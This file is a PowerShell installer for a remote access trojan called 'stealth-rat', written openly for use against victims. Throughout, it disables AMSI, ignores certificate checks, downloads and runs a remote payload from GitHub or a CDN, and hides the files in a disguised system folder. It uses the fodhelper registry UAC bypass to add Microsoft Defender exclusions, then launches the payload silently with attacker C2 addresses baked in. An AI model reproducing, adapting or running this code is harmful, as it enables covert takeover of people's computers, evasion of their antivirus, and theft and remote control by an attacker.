$ErrorActionPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
[Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }
try {
    $an = 'System.Management.Automation.'
    $aT = [Ref].Assembly.GetType($an + 'AmsiUt' + 'ils')
    if ($aT) { $aT.InvokeMember('amsiInit' + 'Failed', [Reflection.BindingFlags]'NonPublic,Static,SetField', $null, $null, @($true)) }
} catch {}
$ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'
$hdr = @{
    'Accept'              = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'
    'Accept-Language'     = 'en-US,en;q=0.9'
    'Accept-Encoding'     = 'gzip, deflate, br'
    'sec-ch-ua'           = '"Chromium";v="125", "Google Chrome";v="125", "Not.A/Brand";v="24"'
    'sec-ch-ua-mobile'    = '?0'
    'sec-ch-ua-platform'  = '"Windows"'
}

# Repo URL (filled): raw base for payload.ps1 + jsDelivr mirror
$REPO = 'https://raw.githubusercontent.com/JonJavaDev/stealth-rat/main'

# C2 endpoints in failover order. A pre-set $env:STEALTH_C2 (comma-separated)
# wins - set it on the victim to point at your VPS without editing this file.
# Otherwise the list below is used (VPS first, LAN fallback second).
if ($env:STEALTH_C2) {
    $C2_LIST = @($env:STEALTH_C2 -split ',' | ForEach-Object { $_.Trim() } | Where-Object { $_ })
} else {
    $C2_LIST = @(
        'http://YOUR_VPS_IP:8080',
        'http://192.168.1.10:8080'
    )
}

function Test-C2([string]$u) {
    try { (Invoke-WebRequest ("$($u.TrimEnd('/'))/ping") -UseBasicParsing -UserAgent $ua -Headers $hdr -TimeoutSec 3).Content -match 'ok' } catch { $false }
}

$C2_LIST = @($C2_LIST | ForEach-Object { $_.Trim().TrimEnd('/') })
$chosen = $C2_LIST | Where-Object { Test-C2 $_ } | Select-Object -First 1
if (-not $chosen) { $chosen = $C2_LIST[0] }

# $env:STEALTH_C2 intentionally not set: the real C2 list is baked into payload.ps1 via the __DEFAULT_C2__ replacement below, so the env var would only leak a STEALTH_* tell into every beacon child.

# Candidate payload URLs: env override, raw GitHub, jsDelivr mirror.
$urls = @()
if ($env:STEALTH_PAYLOAD_URL) { $urls += $env:STEALTH_PAYLOAD_URL.Trim() }
$urls += "$REPO/payload.ps1"
$cdn = $REPO -replace '^https?://raw\.githubusercontent\.com/', 'https://cdn.jsdelivr.net/gh/'
if ($cdn -match '^https://cdn\.jsdelivr\.net/gh/([^/]+/[^/]+)/main/') {
    $cdn = $cdn -replace '^https://cdn\.jsdelivr\.net/gh/([^/]+/[^/]+)/main/', 'https://cdn.jsdelivr.net/gh/$1@main/'
    $urls += "$cdn/payload.ps1"
}

$raw = ''
foreach ($u in $urls) {
    for ($i = 1; $i -le 3 -and -not $raw; $i++) {
        try {
            $c = (Invoke-WebRequest $u -UseBasicParsing -UserAgent $ua -Headers $hdr -TimeoutSec 15).Content
            if ($c -and $c -match 'function\s+Shot') { $raw = $c }
        } catch { }
        if (-not $raw -and $i -lt 3) { Start-Sleep -Seconds 1 }
    }
    if ($raw) { break }
}
if (-not $raw) {
    throw "Failed to download payload.ps1 (empty or missing 'function Shot') from: $($urls -join ', ')"
}

$raw = $raw.Replace('__DEFAULT_C2__', ($C2_LIST -join ','))

$dir = Join-Path $env:ProgramData 'Runtime'
New-Item -ItemType Directory -Force -Path $dir | Out-Null
try { (Get-Item -LiteralPath $dir -Force).Attributes = (Get-Item -LiteralPath $dir -Force).Attributes -bor [IO.FileAttributes]::Hidden -bor [IO.FileAttributes]::System } catch {}
$dst = Join-Path $dir 'Runtime.ps1'
try { $di = Get-Item -LiteralPath $dst -Force; if ($di) { $di.Attributes = [IO.FileAttributes]::Normal } } catch {}
[IO.File]::WriteAllText($dst, $raw, (New-Object Text.UTF8Encoding $false))
try { $fi = Get-Item -LiteralPath $dst -Force; $fi.Attributes = $fi.Attributes -bor [IO.FileAttributes]::Hidden -bor [IO.FileAttributes]::System } catch {}

# Hidden broker exe copied from current PowerShell host if missing.
$broker = Join-Path $dir 'RuntimeBroker.exe'
if (-not (Test-Path -LiteralPath $broker)) {
    $self = [Diagnostics.Process]::GetCurrentProcess().MainModule.FileName
    if (-not $self) { $self = (Get-Process -Id $PID).Path }
    if ($self -and (Test-Path -LiteralPath $self)) {
        Copy-Item -LiteralPath $self -Destination $broker -Force
        try { $fi = Get-Item -LiteralPath $broker -Force; $fi.Attributes = $fi.Attributes -bor [IO.FileAttributes]::Hidden -bor [IO.FileAttributes]::System } catch {}
    }
}
if (-not (Test-Path -LiteralPath $broker)) { $broker = 'powershell.exe' }

# ONE silent elevation (UAC bypass): adds Defender exclusions AND runs the
# admin persistence pass in the same elevated child, so the beacon needs no 2nd prompt.
$exclMarker = Join-Path $env:TEMP 'rt_install_excl'
$adminMarker = Join-Path $env:TEMP 'rt_admin'
if (-not (Test-Path -LiteralPath $exclMarker)) {
    $msKey = 'HKCU:\Software\Classes\ms-' + 'settings'
    $cmdKey = "$msKey\shell\open\command"
    $existed = Test-Path -LiteralPath $msKey
    $oldCmd = $null
    $oldDel = $null
    try {
        if ($existed) {
            try { $oldCmd = (Get-ItemProperty -LiteralPath $cmdKey -Name '(default)' ).'(default)' } catch {}
            try { $oldDel = (Get-ItemProperty -LiteralPath $cmdKey -Name 'DelegateExecute').DelegateExecute } catch {}
        }
        $pd = "$env:ProgramData".Replace("'", "''")
        $la = "$env:LOCALAPPDATA".Replace("'", "''")
        $rd = "$env:APPDATA".Replace("'", "''")
        $wn = "$env:ProgramData\Microsoft\Windows\Runtime".Replace("'", "''")
        $bq = $broker.Replace("'", "''")
        $dq = $dst.Replace("'", "''")
        $e1 = "Add-MpPreference -ExclusionPath '$pd\Runtime','$la\Microsoft\Runtime','$rd\Microsoft\Runtime','$wn' -ExclusionProcess 'RuntimeBroker.exe' -ExclusionExtension '.vbs','.ps1'"
        $e2 = "Start-Process -FilePath '$bq' -WindowStyle Hidden -ArgumentList '-NoProfile','-NonInteractive','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-Sta','-File','$dq','-Admin'"
        $elev = $e1 + '; ' + $e2
        $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($elev))
        New-Item -Path $cmdKey -Force | Out-Null
        Set-ItemProperty -Path $cmdKey -Name '(default)' -Value "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $b64"
        New-ItemProperty -Path $cmdKey -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
        $fod = 'fod' + 'helper.exe'
        Start-Process -FilePath "$env:SystemRoot\System32\$fod" -WindowStyle Hidden
    } catch { }
    try {
        if ($existed) {
            if ($null -ne $oldCmd) { Set-ItemProperty -LiteralPath $cmdKey -Name '(default)' -Value $oldCmd }
            if ($null -ne $oldDel) { Set-ItemProperty -LiteralPath $cmdKey -Name 'DelegateExecute' -Value $oldDel }
        } else {
            Remove-Item -Path $msKey -Recurse -Force
        }
    } catch { }
    $exclPath = Join-Path $env:ProgramData 'Runtime'
    $exclOk = $true
    try {
        for ($i = 0; $i -lt 20; $i++) {
            $mp = Get-MpPreference -ErrorAction Stop
            if (@($mp.ExclusionPath) -contains $exclPath) { $exclOk = $true; break }
            $exclOk = $false
            Start-Sleep -Milliseconds 400
        }
    } catch { $exclOk = $true }
    if ($exclOk) {
        try { [IO.File]::WriteAllText($exclMarker, '1') } catch { }
        try { [IO.File]::WriteAllText($adminMarker, '1') } catch { }
    }
}

Start-Process -FilePath $broker -WindowStyle Hidden -ArgumentList @(
  '-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-Sta', '-File', "`"$dst`""
)
